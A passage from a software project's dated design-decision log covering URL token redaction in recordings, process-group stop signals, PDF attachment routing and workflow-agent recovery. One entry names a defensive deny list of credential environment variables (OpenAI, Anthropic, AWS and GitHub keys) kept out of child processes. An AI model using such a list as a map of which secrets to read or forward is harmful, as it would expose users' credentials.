In the query loop, `{key}` takes the literal spellings `token`, `ticket`, `internal`, `Ticket`,
`TICKET`, `tIcKeT`, `Internal`, `INTERNAL`, `Token` and `api_key`. The already-withheld
case must start with the marked path as well as the marked ticket to keep testing idempotence.
The harmless-URL loop keeps its ordinary web paths and its loopback WebSocket path.

Two other tables in `redaction_urls.rs` compare complete strings. After path withholding,
`withholds_userinfo_query_and_fragment` expects the following non-loopback rows in source order:

```text
wss://%5Bredacted%5D@host:9119/%5Bredacted%5D?mode=1
ws://host/%5Bredacted%5D?token=%5Bredacted%5D&mode=1
wss://%5Bredacted%5D@host/%5Bredacted%5D
ws://%5Bredacted%5D@host/%5Bredacted%5D
wss://%5Bredacted%5D@h/%5Bredacted%5D?token=%5Bredacted%5D&mode=1#%5Bredacted%5D
ws://host/%5Bredacted%5D?token=%5Bredacted%5D&mode=1
```

The userinfo-only row with an absent path keeps its original output. For
`ticket_internal_and_mixed_case_keys`, the expected strings become:

```text
ws://host/%5Bredacted%5D?Ticket=%5Bredacted%5D
ws://host/%5Bredacted%5D?api_key=%5Bredacted%5D&internal=%5Bredacted%5D
ws://host/%5Bredacted%5D?INTERNAL=%5Bredacted%5D&TOKEN=%5Bredacted%5D
ws://host/%5Bredacted%5D?mode=1&Token=%5Bredacted%5D&y=2
ws://host/%5Bredacted%5D?to%6Ben=%5Bredacted%5D&mode=1
ws://host/%5Bredacted%5D?Api%5FKey=%5Bredacted%5D&mode=1
ws://host/%5Bredacted%5D?apiKey=%5Bredacted%5D&accessToken=%5Bredacted%5D&password=%5Bredacted%5D
ws://host/%5Bredacted%5D?client_secret=%5Bredacted%5D&Authorization=%5Bredacted%5D
```

The two debug-format rows in `record_file.rs` also use remote `wss` endpoints with `/api/ws`.
Their formatted endpoints lose that path, but their substring assertions do not compare it.

**Existing recordings.** Issue #612 counted 33 JSON Lines files and 29 named replays. At
`5aaca89a`, `fixtures/frames/` holds 35 `.jsonl` files. In
`crates/hermes-client/tests/integration/fixtures_replay.rs`, `listed_fixtures` checks the
file count and `listed_fixtures_exist` checks the 31 entries in `NAMES`. Keep the files and
named replays as written until a future recording replaces one. No bulk re-recording is needed.
`each_replays_recorded_inbound_sequence` compares replay output with inbound frames read
directly from disk. It never re-runs `clean_url`.

**Stopping the status command (stop outcome 2).** At the reviewed commit, all five
`kill_group` calls in `crates/talaria-tui/src/status/command.rs` send the immediate Unix
kill signal (`Signal::KILL`). The status module has no `Signal::TERM` call. Adopt the
following behavior for the whole process group:

| Stop condition in `command.rs` | Signal and wait |
| --- | --- |
| Timeout at line 261 (`timeout_at` returned `Err(_)`), or asynchronous `StatusCommandService::shutdown` at line 594 | Send the termination request (`Signal::TERM`). Check group liveness every 10 ms for at most 100 ms. Finish the wait as soon as the group is gone. Send `Signal::KILL` if it is still alive at the deadline. |
| Normal leader exit at line 261 (`timeout_at` returned `Ok(_)`), shutdown races with startup at line 253, a pipe exceeds its byte cap at line 349, or synchronous `Drop` runs at line 606 | Send `Signal::KILL` immediately. Normal refreshes gain 0 ms of deliberate waiting. |

Keep `child.start_kill()` at line 262 after group handling and the empty non-Unix stub at
line 401. The 250 ms `DRAIN_GRACE` at line 25 bounds a pipe task after signalling, separately
from the 100 ms group wait. The existing acceptance bounds in
`crates/talaria-tui/tests/integration/status_command.rs` still apply without test edits.
`timeout_kills_the_command_and_its_helpers` sets a 300 ms run limit, expects `TimedOut` and
requires return in under 1500 ms. `shutdown_kills_a_command_in_flight` requires shutdown to
return in under 1500 ms with the leader already gone. Both require the helper gone within
2 seconds. The implementation must pass both tests with the new signal sequence.

**Settled neighbours.** Checked `is_secret_key` and the recursive object and array walk in
`contains_secret_key` in `crates/talaria-core/src/settings/secrets.rs` against
`secret_rule_matches_hermes` in `crates/talaria-core/tests/integration/settings_secrets.rs`.
Nested settings secrets keep that rule. Checked `build_child_env` and `DENIED_PROVIDER_KEYS`
in `crates/talaria-tui/src/status/env.rs` against `env_provider_key_names_never_forward` in
`crates/talaria-tui/tests/integration/status_contract.rs`. The same four names remain denied
in every letter case, even when allowed explicitly: `OPENAI_API_KEY`, `ANTHROPIC_API_KEY`,
`AWS_ACCESS_KEY_ID` and `GITHUB_PAT`.

**Issues this answer creates.** The following two implementation titles are outside the decision
set in #612. Talaria v0.9.5 carries both under #783, Unit B.

- Withhold non-loopback WebSocket paths in the recorder and update the format and URL tests — `not in this set`.
- Give status commands a bounded termination period on timeout and asynchronous shutdown — `not in this set`.

**Costs and revisit conditions.** Remote-attach recordings also hide Hermes’s own WebSocket
endpoint path (`/api/ws`). Revisit the path rule if a recorded capability in a copied path can
be used from another machine, or if a routing failure requires distinguishing two remote paths
that now record identically. Revisit the stop rule if a cooperative command demonstrably needs
more than 100 ms to finish cleanup, or if the grace period causes either existing test to miss
its return or helper-removal bound.

## 2026-11-28 — Keep `file.attach` for PDF attachments (confirmed by the owner on 2026-12-28)

**Context.** Talaria does not sniff PDFs as images (`crates/talaria-core/src/attachments/sniff.rs:16-28,33-43`) and instead sends a dropped PDF through `file.attach` (`crates/talaria-app/src/attachments.rs:836,906,1177`; tested in `crates/talaria-app/tests/integration/attachments_service.rs:908`, while `pdf.attach` is generated at `crates/hermes-contract/src/generated/methods.rs:1323` and `generated/native.rs:160`). Inspected against the pinned Hermes tag `v0.23.1` (`3b421578588243f920886e6fe79a6faa87ea026e` in `crates/hermes-contract/PINNED`):
(1) `file.attach` on a Talaria session runs the session-authority handler `attach_file` (`gateway/session_ancillary.py:137-180`, registered at `:32`, not the legacy handler at `tui_gateway/methods_prompt.py:1117-1137`). `_stage_session_file_attachment` (`tui_gateway/prompt_attachments.py:278-355`) stages the path without PDF conversion and returns `ref_text: "@file:<path>"`. On the next turn, `gateway/session_context_refs.py:18-31` and `agent/context_references.py:511,541,593-598,683-691` expand that reference to a binary-file pointer on disk, and the model reads the PDF text layer with `read_file` via `_read_extracted_document` (`tools/file_tools.py:427-470,1162`) and `tools/read_extract.py:31-36` (`anydoc` converter, 50 MiB cap, bundled via `firecrawl-anydoc==0.2.4` on Python 3.14+ in `pyproject.toml:69`).
(2) `pdf.attach` (`tui_gateway/methods_prompt.py:1059-1114`) renders pages to PNG images via `pdftoppm -png -r 150` (120 s limit) and queues them as image attachments. It requires a session in the legacy gateway table `_sess_building`/`_sessions` (`methods_prompt.py:1066`, error 4001 `session not found`), `pdftoppm` (`poppler-utils`) on `PATH` (`:1069-1070`, error 5028), a `path` or `content_base64` (`:1073-1074`, error 4015), `%PDF-` bytes (`:1366-1367`, error 4017) or an existing `.pdf` path (`:1376-1379`, error 4016), at most 50 MiB (`prompt_attachments.py:22`, `methods_prompt.py:1380-1382`, error 4018), at most 25 pages per call (`prompt_attachments.py:23`, `:1399-1401`, error 4019), and a non-empty render (`:1093-1100`, error 5028); verified in `tests/tui_gateway/test_tui_gateway_server.py:18696-18744` (`test_pdf_attach_requires_poppler`, `test_pdf_attach_rejects_non_pdf_bytes`, `test_pdf_attach_requires_path_or_bytes`). A session Talaria creates cannot be served by `pdf.attach` at Hermes `v0.23.1`: `gateway/session_controls.py:221-288` registers `file.attach` and `image.attach_bytes` (`:265`) but not `pdf.attach` (`-32601`), WebSocket fallback (`tui_gateway/ws.py:401-409`, `tui_gateway/ws_legacy_fallback.py:53-62`) routes to `_sess_nowait` (`tui_gateway/session_registry.py:304-320`), and every authority session fails with `4001 session not found` before checking poppler (`tests/hermes_cli/serve_handler_ledger.json:509` marks `pdf.attach` as legacy fallback / undecided, whereas `file.attach` at `:440` is authority).
(3) Searching Hermes `v0.23.1` across `ui-tui/` (663 files: one test match at `ui-tui/src/__tests__/useComposerState.test.ts:32`, zero calls to `pdf.attach` or `file.attach`), `cli.py` (no matches), and `hermes_cli/**/*.py` (seven non-attachment matches in `config.py`, `config_defaults.py`, `env_loader.py`, `kanban_db.py`) shows Hermes's own clients have no PDF attachment path: the Ink client (`ui-tui/src/app/submissionCore.ts:536-562`) only stages PNG/JPEG/GIF/WebP as images and submits a PDF path as ordinary prompt text on session-authority connections, and legacy Ink (`:564-573`, `tui_gateway/methods_prompt.py:1155-1178`) plus the classic CLI (`hermes_cli/cli_tui_runtime_mixin.py:124-134`, `hermes_cli/cli_terminal_input.py:33-36`) rewrite non-image drops to `[User attached file: <path>]`.

**Decision.** Keep today's `file.attach` behaviour for dropped PDFs; no follow-up issue. Rejected option 1 — send PDFs with `pdf.attach`: every Talaria session fails with `4001 session not found` at Hermes `v0.23.1`, and even on legacy sessions it requires `pdftoppm` on the gateway host, an image-capable model, and a 25-page cap. Rejected option 2 — refuse PDFs: that would remove a working path by which the model reads PDF text through `read_file`, and Hermes's own terminal clients do not refuse PDFs either.

**Costs and revisit conditions.** The model reads the PDF text layer only (not scanned pages or figures without OCR), pays one `read_file` tool call, and depends on `firecrawl-anydoc` being installed (bundled on Python 3.14+; otherwise `tools/read_extract.py:137-150` returns a repair hint). Because Talaria sends a file path with `data_url: None` (`crates/talaria-app/src/attachments.rs:919-923`), a remote gateway cannot read a local-only PDF (`tui_gateway/prompt_attachments.py:311-312`). Revisit when Hermes promotes `pdf.attach` to a session-authority handler or when Talaria adds attachment byte upload for remote gateways.

## 2026-11-28 — A usage-limit card is not a prompt and not a need

**Context.** When Hermes refuses a turn because a usage limit was reached, the failed turn's
`error_surface` can name smaller models to switch to and a credits action.

**Decision.** Talaria shows a card on the prompt stack. It lists the suggestions and Hermes's
own credits sentence, offers to switch to the first suggested model, and has a dismiss choice.
The card is not a prompt and not a need: the failed turn stays failed, its error notice stays,
and the seat reports `error`, never `blocked`, while the card is open. Confirming sends one
model change for that session without saving a default, and the turn is retried once only
after Hermes commits the change. Any other answer keeps the card and retries nothing.

**Rejected.** Modelling the card as a prompt would make the seat look blocked on the operator
and would let fleet answers reach it. Retrying before the change is committed could resend the
turn to the model that was just refused.

**Revisit when** a usage limit should pause the seat instead of failing the turn.

## 2026-11-28 — The pager copies the finished reply at or below its top cell

**Context.** The transcript pager can scroll a conversation, and `/copy` can copy a numbered
reply. Nothing in the pager copied the reply the operator was looking at.

**Decision.** `y` in the pager (`pager_copy`) copies the first finished assistant reply at or
below the cell at the top of the pager. It uses the `/copy` rules: styling removed, code fences
kept, and nothing over 100,000 characters. The reply keeps the number `/copy` would give it, and
the `/copy` success sentence is shown in the pager footer and committed to scrollback. When no
finished reply is at or below the top, the sentence is `No reply below this point to copy.`, not
the `/copy` miss sentence, because the operator chose a place, not a number. The pager stays
open.

**Costs and revisit conditions.** The top cell is the only anchor, so to copy a reply further
down the screen the operator scrolls it to the top first. Revisit when the pager grows a cursor
inside a cell.

## 2026-11-28 — A rewind-picker fork is a branch through the row before the prompt

**Context.** The rewind picker could cut the session in front (`c`) and restore files (`f`).
Operators also need to start a new session from before a chosen prompt and keep the one they
have. Hermes offers three routes to that: `session.branch`, `session.mutate` operation `rewind`,
and `session.mutate` operation `branch`.

**Decision.** `b` on the actions screen sends `session.mutate` operation `branch` with
`through_message_id`, the stored row just before the prompt. The domain core computes that id.
The application opens the child by the path `/branch` already takes, and the parent stays on the
gateway, detached and not rewound. `session.branch` is not used, and operation `rewind` is
never sent. The oldest prompt has no earlier row, so its fork starts a new session through
`AppEffect::ClearSession` unchanged. The prompt waits in `AppState.fork_prefill` until the new
session opens; there is no second way to create a session. The prompt goes into an empty
composer, a draft is never overwritten, and attachments are not copied.

**Costs and revisit conditions.** A fork copies the conversation through the chosen row, so a
long session makes a long child. Revisit when the Hermes release in
`crates/hermes-contract/PINNED` drops `through_message_id` from operation `branch`.

## 2026-11-28 — The status record is Talaria's only report to Herdr

**Context.** Talaria reported its state to old Herdr by running `herdr pane report-agent`, and
listed old Herdr's terminals as fleet rows.

**Decision.** Both are removed. The status record that a terminal which answered the startup
probe receives is the only report, and `[herdr] report_state` switches it. The fleet lists
Hermes and Agent Client Protocol (ACP) sessions. `talaria herdr panes` stays as a read-only
listing.

**Costs and revisit conditions.** A terminal that did not answer the startup probe gets no
report. Revisit if an operator needs fleet rows for terminals that are not Talaria sessions.

## 2026-11-24 — Use the same workflow selection across terminal widths

Wide windows show the run, phases and agents as connected cards. Narrow windows
show an outline backed by the same node identities. A wheel event, a click and a
keystroke each select from the same visible projection. Shrinking a desktop diagram
would hide labels. Revisit the layout when real runs expose relationships the journal
does not currently record.

## 2026-11-24 — Show recorded workflow relationships and capture the mouse only on request

The workflow view draws containment from the run journal. An operator can follow a
phase to an agent and open its transcript. Drawing execution dependencies between
siblings would require an authoritative record of those dependencies.

The transcript and workflow overlays accept wheel events when the operator enables
`/layout mouse` or the startup setting. Enabling mouse reporting across the whole
client would interfere with ordinary text selection and native scrollback in chat.
Revisit the graph when the runner records scheduling dependencies, and extend mouse
reporting to another view when it has an interaction to handle.

## 2026-11-23 — A stopped workflow agent is parked for the operator

**Decision.** When an agent's turn ends interrupted or cancelled and the stop was not part of
stopping the run (a run stop, a budget stop, or the view's restart of a running agent), the call
is parked through the existing parked-call mechanism. The answers are `fail`, `rerun`, `abort`
and the new `use-reply`, which takes the next settled turn on the same Hermes session as the
call's result and checks it like any reply. A run started with `--on-unknown fail` fails the call
at once with the stop reason. The stop-agent key in the workflow view asks for confirmation first.
The stop's source is kept in the settled turn's `result_meta.stopped_by`, and the view writes a
note file before it sends a stop.

**Rationale.** One accidental keypress ended a run and threw away the plan the agent wrote after
a person typed "continue". The project's rule is to report and recover, with no time limits.

**Rejected.** Failing as before. Rerunning automatically (it pays again and ignores why the agent
was stopped). Any timer on the parked call. A new journal record field for the stop source (about
twenty constructors and older readers).

**Revisited 2026-12-19.** Local fleet triage now answers a parked call through
the same writer as `talaria workflow resolve`. Only a stopped agent offers
`use-reply`. Rerunning can spend tokens and aborting ends the execution, so
each requires a second key confirming the same run, call, attempt and episode.
A change of card cancels the confirmation. The fleet refreshes after publication
because another operator can answer first.

**Revisit when.** Hermes reports who sent a stop or the runner changes how it
identifies a parked call.

## 2026-11-23 — A finished run's result is read with `workflow result`, never with resume

**Decision.** `talaria workflow result <run>` without `--agent` prints a finished run's stored
result exactly as a replaying resume does, never opens an execution and ignores pending restart
requests. The skill, the closing line's hint and the guides point at it.

**Rationale.** `workflow resume --json` on a finished run opens a new, paid execution when a
restart request is pending, and the skill told agents to use it only to read a result.

**Rejected.** Making resume skip pending restarts (restart then resume is the rerun path).

**Revisit when.** Resume gets a read-only mode of its own.

## 2026-11-23 — Stop notes name their turn and are written before the stop is sent

**Decision.** The run-stop and budget-stop paths write a note per target before sending a stop,
as the workflow view does. A note records the attempt, turn and admission it describes; a note
naming another turn is ignored, and resume removes notes whose turn is no longer running.
`use-reply` accepts only a turn first seen after the call parked: the call record keeps the
admissions seen up to then.

**Rationale.** A settlement first read by a later execution has no live "run is stopping" flag,
so the runner's own stop was blamed on a person and parked. A note keyed only by agent outlived
its stop and mislabelled the next one. A reply that settled before the stop could be adopted.

**Rejected.** Clearing every note when an execution starts (it would lose live run-stop notes).

A stop that finds a note already naming the same turn leaves it alone, so an earlier stop that
did go out keeps its source.

**Revisit when.** The view can read admission ids directly. Known limit: when the runner dies right after a
budget stop, the next resume ends `budget_exhausted` without running that agent, and one more
resume runs it.

## 2026-11-23 — Failed agents are rerun by a command that reuses the view's restart request

**Decision.** `talaria workflow restart <run> <agent>` writes the same request file the workflow
view's restart key writes, and `talaria workflow resume` then opens a new execution. `talaria
workflow result <run> --agent <agent>` prints one kept value.

**Rationale.** A calling agent had no supported way to rerun one failed agent or read a finished
agent's value, so it parsed the journal by hand and started a second run.

**Rejected.** A separate rerun path inside a live runner.

`restart` takes only an agent whose latest attempt failed or was stopped, one whose turn a recorded
stop ended, and one waiting after an answer. A parked agent is answered with `resolve`, and any
other unfinished agent is continued by `resume`: restarting a turn that completed would pay for
it twice.

**Rejected (continued).** Accepting every agent that is not finished (it corrupted a journal
waiting on a retry and discarded completed replies). Accepting a running turn the run's stop
targeted (its reply may have completed).

**Revisit when.** Resume should rerun only the failed agents that were asked for; today a new
execution reruns every failed agent the script reaches, and `restart` lists them.

## 2026-11-23 — An isolated agent's uncommitted work is saved to a branch

**Decision.** When an agent with worktree isolation is cut short, fails or is stopped and its
worktree has uncommitted changes, Talaria commits them to a new branch
(`talaria/wf/<run>/<digest>-<n>-saved`) through a temporary index, without touching the worktree,
its index or its branch. Hooks and signing are off for those commands. The branch name travels in
the cut-short mark and at the end of the failure reason. Agents without isolation, including
every run outside a git repository, run in the run's folder directly: the result lists that folder
as one they ran in without isolation, where anything they changed is already there and nothing
is saved. A parked call's worktree is saved when it parks and again before a rerun. A save keeps
what git can read, names the paths it skipped, and switches off filter programs the repository
itself configures (the user's own, such as Git LFS, still run).

**Rationale.** Two cut-short agents left hundreds of changed lines that the calling agent called
"nothing landed".

**Rejected.** Switching or committing on the agent's own branch (it changes what the agent left).
A new field on the `call_finished` record (about nineteen constructors across branches in
flight).

**Revisit when.** The journal's record format next changes; or saved branches pile up and need
their own clean-up rule.

## 2026-11-23 — Worktree clean-up accepts a merged folder on an agent's own branch

**Decision.** `workflow worktrees remove` removes a clean worktree whose HEAD is an ancestor of
the source checkout's HEAD even when the agent switched branches. It deletes the run's branch and
the agent's branch only when each is fully merged, and the agent's branch only when the first line
of its reflog is a creation dated inside the run; a branch whose reflog expired is kept.

**Rationale.** The skill tells agents to create named branches, so every such folder was kept
forever with a reason that did not apply.

**Rejected.** Telling agents to stay on the branch Talaria created (existing scripts depend on
named branches).

**Revisit when.** A repository with reflogs disabled needs clean-up.

## 2026-11-23 — Agents record lessons in a notes file, not in the skill

**Decision.** `talaria workflow lessons` prints `lessons.txt` in the configuration folder and
`lessons add --run <run> <text>` appends one dated line. The skill tells agents to read the notes
as unreviewed, to record only what they verified from a run's own outcome or journal, and to tell
the developer what they recorded.

**Rationale.** Agents are told not to edit the skill, so an agent had nowhere to put a lesson. Two of
the four lessons one agent drafted were wrong, so the notes are labelled unreviewed.

**Rejected.** Letting agents edit the skill. Writing into the repository. A prune command (the
developer edits the file by hand; the listing shows the newest 50 entries).

**Revisit when.** A wrong note misleads a later run; then entries need review before agents read
them.

## 2026-11-23 — The build's commit reaches the manifest from the command-line crate

**Decision.** A build script in `talaria-cli` reads the commit and tree state and passes them to
the runner, which writes `talaria_commit` and `talaria_tree` into the manifest.

**Rationale.** Three runs made by three different local builds all said the same version.

**Rejected.** A build script in `talaria-workflow` (every dependent crate would rebuild whenever
HEAD or the index changes).

**Revisit when.** Another binary starts writing runs.

## 2026-11-23 — The second press of the interrupt key waits 110 ms

**Decision.** A second press of the interrupt key inside the 2 second window does not interrupt at
once. It waits a settle time of 110 ms. With no further press of the key in that time, the turn is
interrupted by a timer. A further press, read at any time before the interrupt is sent, means the
key is held: the pending interrupt is cancelled and presses are ignored until they stop for the
settle time. The timer does not settle while input is still waiting to be read. Ctrl+C interrupts
at once.

**Rationale.** A terminal sends a held key as a stream of ordinary presses, so holding Esc for
half a second armed on the first and confirmed on the second. A stream from auto-repeat is fast
and regular; two deliberate taps are not followed by a third within a tenth of a second.

**Rejected.** Asking the terminal to mark repeats (not every terminal can, and it changes every
key event the application reads). A longer settle time (it delays every interrupt). Treating a
late press as a third tap (a busy application reads queued presses late, and that would let a held
key through).

**Revisit when.** People with a slow key repeat rate, more than 110 ms between repeats, report
that holding the key interrupts; or the delay before an interrupt is noticed.

## 2026-11-23 — The interrupt key must be pressed twice

**Decision.** While a turn runs, the first press of the key bound to `interrupt` (Esc by default)
arms a confirmation for 2 seconds and the working row says so; a second press inside that time
interrupts. Ctrl+C interrupts at once. Everything else Esc does is unchanged: closing a view or a
menu, the voice cutoff, and the double Esc on an idle composer that opens rewind, with its own 600
ms window.

**Rationale.** A person who had opened a workflow agent's session pressed Esc to leave it and
stopped the agent's turn. One stray key should not end a long turn.

**Rejected.** Holding the key for a time. Asking twice for Ctrl+C as well (it is a deliberate
chord). A setting for the window.

**Revisit when.** People report the second press as friction, or want the window configurable.

## 2026-11-23 — Resume runs again the agents a run stop interrupted

**Decision.** A turn that ended because the run was being stopped (`stopped_by: run_stop`), read
by an execution that is not itself stopping, starts a new attempt at once: a retry finish is
journaled for the old attempt, uncommitted work in the agent's folder is saved to a branch, and
the agent runs again in a new session.

**Rationale.** The person stopped the run, not the agent, and `workflow resume` is the request to
continue. Failing the agent made the script see a null result for work nobody judged.

**Rejected.** Failing it and leaving the rerun to a second resume (the earlier behaviour).
Parking it for the operator (the stop was the runner's own, so there is nothing to decide).
Sending the prompt again in the same session to keep its context (cheaper, but it changes how
an attempt maps to a session and needs its own design; revisit below).

**Revisit when.** Long agents are often cut by gateway restarts and rerunning them from the start
costs too much; then consider continuing in the same session.

## 2026-11-23 — Left arrow leaves a workflow agent's session the way Enter entered it

**Decision.** Opening an agent from the workflow view remembers the session that was open. In the
agent's session the action `workflow_agent_back` (Left by default) is live only on an empty
composer with nothing else open; it switches back to the remembered session and reopens the run
view with that agent selected. The line above the composer shows the key while it is live. The
memory is keyed to the stored session id, confirmed when the switch lands, and dropped on any
other switch. A session whose stored id equals its runtime id is remembered, because that is
what the Hermes session authority sends (corrected the same day; the first version refused it
and so never worked on a real gateway). The action has its own
key context, so it cannot collide with the composer's cursor key.

**Rationale.** Enter moved the whole window into the agent's session and nothing led back except
the session picker.

**Rejected.** Hard-coding Left. A history of every session visited. Returning by runtime id (it
could reach the wrong session).

**Revisit when.** Agent sessions need more keys of their own.

## 2026-11-23 — A workflow process line is hidden only when its run is confirmed

**Decision.** While a run is running, the Workflow line above the composer shows a spinner and the
time since the run started, from the run's own records. The line for the background process that
is that run is not drawn when the process is confirmed to carry the run the Workflow line shows: a
`resume` command names its run, and a `run` prints the run first. A workflow process that cannot
be confirmed keeps its line, named after the workflow command, with a JSON output line shortened
to its event name. Other processes are unchanged.

**Rationale.** The two lines said the same thing, one of them as the first command of a shell line
and a raw JSON event, and neither moved. Guessing which process is which run from start times
could hide a live process.

**Rejected.** Matching a process to a run by start time.

**Revisit when.** The runner puts the run id on every line it prints, or in something the
gateway's process list carries; then a window that attached late can confirm the link too.

## 2026-11-23 — The token budget counts tokens except cache reads

**Decision.** A run's token budget, `spend.tokens`, `tokens_spent` in `workflow list` and
`budget.spent()` in a script all leave cache reads out. Cache reads are reported beside them as
`cache_read_tokens`, and text output reads "N tokens + M cache reads". Cache writes stay counted.
A turn whose cache reads Hermes did not report is counted in full and the output says for how many
turns that happened (`cache_unknown_turns`). Journals written before this change have no figure,
so every one of their turns shows as unknown.

**Rationale.** In a real run cache reads were about 95% of the total and cost a fraction of other
tokens, so a budget that counted them measured mostly cache reads.

**Rejected.** Estimating the split when it is unknown. A `session.stats` call after every turn.
Keeping `tokens` as the folded total and adding a second field for the counted part (the budget's
own messages compare against `tokens`).

**Revisit when.** Hermes reports per-turn cache reads in a settled turn's usage, or a provider
bills cache reads at a rate worth budgeting.

## 2026-11-23 — An ignored build folder is deleted only when it is verified

**Decision.** `workflow worktrees remove` without `--force` treats an ignored folder as build
output only when its name is on the list and a marker on disk confirms it: `CACHEDIR.TAG` or
`.rustc_info.json` in `target`; `CACHEDIR.TAG` in `.pytest_cache`, `.mypy_cache` and
`.ruff_cache`; `pyvenv.cfg` in `.venv`; only compiled files in `__pycache__`; `package.json`
beside `node_modules`; a project manifest beside `dist` or `build`. A symbolic link is never build
output. A listed name that fails its check keeps the worktree, and the output says why.

**Rationale.** A name says nothing about contents. A hand-made folder called `build` would have
been deleted without a word.

**Rejected.** Reading the marker's contents. Walking the folder (too slow for `node_modules` and
`target`).

**Revisit when.** A tool changes its marker, or a real build folder is refused (a monorepo whose
manifest is a link, for example).

## 2026-11-23 — A run that completes with failures exits 5

**Decision.** `workflow run` and `workflow resume` exit 5 when the script returned but at least
one agent failed. The result and the failed agents are printed exactly as before. The other codes
are unchanged: 0 completed, 1 failed, 2 refused, 3 aborted, 4 budget exhausted.

**Rationale.** With exit 0 a caller that reads only the exit code, a shell chain or the gateway's
"process finished" notice, took a run with a failed agent for a clean one.

**Rejected.** Reusing 1 (it means the run itself failed and has no result).

**Revisit when.** A caller is found that starts a run again on any non-zero code.

## 2026-11-23 — No job follows Hermes releases

**Decision.** The daily `Hermes sync` workflow is deleted, with its tests. It compared the newest
Hermes release with the tested-against record, regenerated the contract on a branch and opened an
issue for each release. Nothing replaces it. The contract is regenerated by hand
(`tools/contract-gen/contract_gen.py bump`) when Talaria is next tested against a newer Hermes.
The weekly drift report in the `Hermes contract` workflow stays: it writes a summary and cannot
fail.

**Rationale.** Talaria does not pin Hermes, and Hermes ships a release every few days. A job that
opens an issue per release produces work nobody intends to do: it had left two open "needs a
manual sync" issues in six days. Talaria either works with the gateway a person runs or gets fixed
when it does not.

**Rejected.** Keeping the job on manual dispatch only (a second way to do what one command does).
Deleting the weekly drift report too (it costs nothing and nobody has to act on it).

**Revisit when.** A gateway change breaks Talaria without anyone noticing for long enough to
matter.

## 2026-11-23 — Worktrees a run keeps are removed by a command, never automatically

**Decision.** `talaria workflow worktrees list` and `remove <run>` are the whole feature. Without
`--force`, `remove` acts only on a run that has reached a final state and only on worktrees that
hold nothing: no changed files, no ignored files other than known build output folders such as `target`,
no commits the source checkout lacks. It deletes their branches with git's own merged check. Everything else is kept and
listed with the reason. With `--force` the run's worktrees and branches go, and the output says
what was discarded and each branch's last commit. The command works only from the run's own
records, inside the run's own worktrees folder and branch prefix, and refuses a run whose runner
holds its lock.

**Rationale.** Runs left dozens of worktrees and branches behind because nothing in the product
acted as their owner. A finished run's folders can hold work nobody has integrated, and an
interrupted run's agents may still be working at the gateway, so removal has to be a deliberate
act that says what it would lose.

**Rejected.** Removing clean worktrees when a run completes. Changing the existing `remove` so it
deletes branches. Trusting git's worktree list in place of the run's records.

**Revisit when.** Automatic removal is wanted, or branches with no record in the run folder turn
up.

## 2026-11-23 — A workflow agent's session is named in the window, and the first prompt into it warns

**Decision.** When the open session belongs to a workflow agent, a line above the composer names
the agent, its state from the run journal, whether the run follows this conversation, and the run.
A session is recognised by its working folder under a run's worktrees folder, or by a session id a
loaded run recorded. The first prompt into such a session returns to the composer with one line of
warning; a second submit sends it. The existing workflow key opens that agent's run.

**Rationale.** An agent's session looked like any other. A person reading a failed, untracked
conversation could be invited to commit work the run never asked for, with nothing on screen to
say so.

**Rejected.** A confirmation on every prompt. Carrying "came from the workflow view" along with
the session, which misses a session reached any other way. Guessing a state when the journal
cannot be read; the line says that it cannot tell.

**Revisit when.** People want `/steer` gated too, or a key that returns to the previous session
exists.

## 2026-11-23 — `workflow check` runs the script against stand-in agents

**Decision.** `talaria workflow check <script>` reads the header and imports, compiles the body
without calling it, then runs the script in the engine against agents that answer at once with
made-up values. It contacts no gateway, starts no agent, writes no run folder. Findings that
cannot depend on an agent's answer are errors; anything else the probe trips on is a warning.

**Rationale.** A lead model built its own syntax checker because Talaria offered none. A syntax
check alone misses what the engine refuses at run time: an unknown option, a tier that is not in
the staffing table, a clock or random call. The probe finds those before any token is spent.

**Rejected.** The mock backend already in the crate (behind a feature, and it needs a rules file).
A scan of the source text (it cannot see options built while the script runs).

**Revisit when.** Scripts appear whose agent calls can only be reached with real answers.

## 2026-11-23 — The skill's size budget is measured on the template

**Decision.** Each skill file is measured as written, with each command placeholder counted as 64
bytes and each profile placeholder as 24. The budgets stay 8192 bytes for `SKILL.md`, 24576 for a
reference and 65536 in total. The rendered text has only a generous upper bound, and passing it
fails with a message that names the Hermes folder path as the cause.

**Rationale.** The limit was checked after the command placeholder had been replaced with a
command that carries the user's Hermes folder path. Whether the skill installed depended on how
long that path was.

**Rejected.** Raising the budget (it is a cost in the lead model's context, not a gateway limit).

**Revisit when.** `SKILL.md` needs to grow: it has about 130 bytes left.

## 2026-11-22 — Talaria does not pin Hermes; it records what it was tested against

**Decision.** Talaria states which Hermes release its contract was generated from and tested
against, and nothing more. A gateway newer than that is an ok row in `talaria doctor`, gets no
connect notice, and never gates or refuses anything. A gateway older than the oldest tested
release gets one plain warning that some methods may be missing. `talaria --version` says "tested
against". The weekly contract drift job reports without failing.

**Rationale.** Hermes ships a release every few days. Talaria works with the gateway the user
runs, or it gets fixed. A warning for every newer release is noise that teaches people to ignore
doctor, and it implies a compatibility promise nobody is keeping. The file
`crates/hermes-contract/PINNED` stays because the contract generator needs exactly one revision to
generate from; it is a record, not a policy.

**Rejected.** Keeping the pin and warning on drift (noise every few days). Renaming the file, the
`hermes_contract::pinned` module and the `pinned_*` compatibility fields in the same pass (a
mechanical change across some sixty files, left for a later pass).

**Revisit when.** A Hermes change breaks Talaria silently often enough that a visible
compatibility signal would pay for itself, or when the internal names are renamed to match.

## 2026-11-22 — Workflow runs get no artificial limits; failures are reported and recovered

**Decision.** A workflow agent runs with no step cap unless the script sets `maxTurns`: Talaria
sends Hermes the no-cap value on `session.create` instead of leaving the profile's setting to
apply. No wall-clock limit and no per-agent token ceiling were added. The run's token budget
remains the only limit. Talaria checks the profile's Hermes configuration and warns, in doctor, in
one session notice and before a workflow run, when `compression.in_place` is false or
`agent.max_turns` is a finite number.

**Rationale.** A run lost an agent to a context overflow and another to a step cap. Both came from
two old profile settings, not from the agents: with `compression.in_place: false` Hermes
compresses by publishing a child session, and its lineage check refuses that for sessions created
with source `tool`, which is what a workflow agent is; and a profile step cap applied to every
agent because Talaria sent a cap only when a script set one. A time limit would have hidden both
causes behind another moving part.

**Rejected.** A per-agent wall-clock limit passed as Hermes's `run_budget`. A per-agent input
token ceiling. Sending the no-cap value for ordinary interactive sessions too (it would make the
profile's own setting and the `/config` entry for it silently do nothing; the warning covers that
case instead).

**Revisit when.** A provider or model produces runaway agents that the token budget stops too late
to be useful.

## 2026-11-22 — An agent that overflows its context is restarted, at most three times, and only on a quiet route

**Decision.** When an agent's turn fails with `failure_reason: context_overflow`, Talaria starts
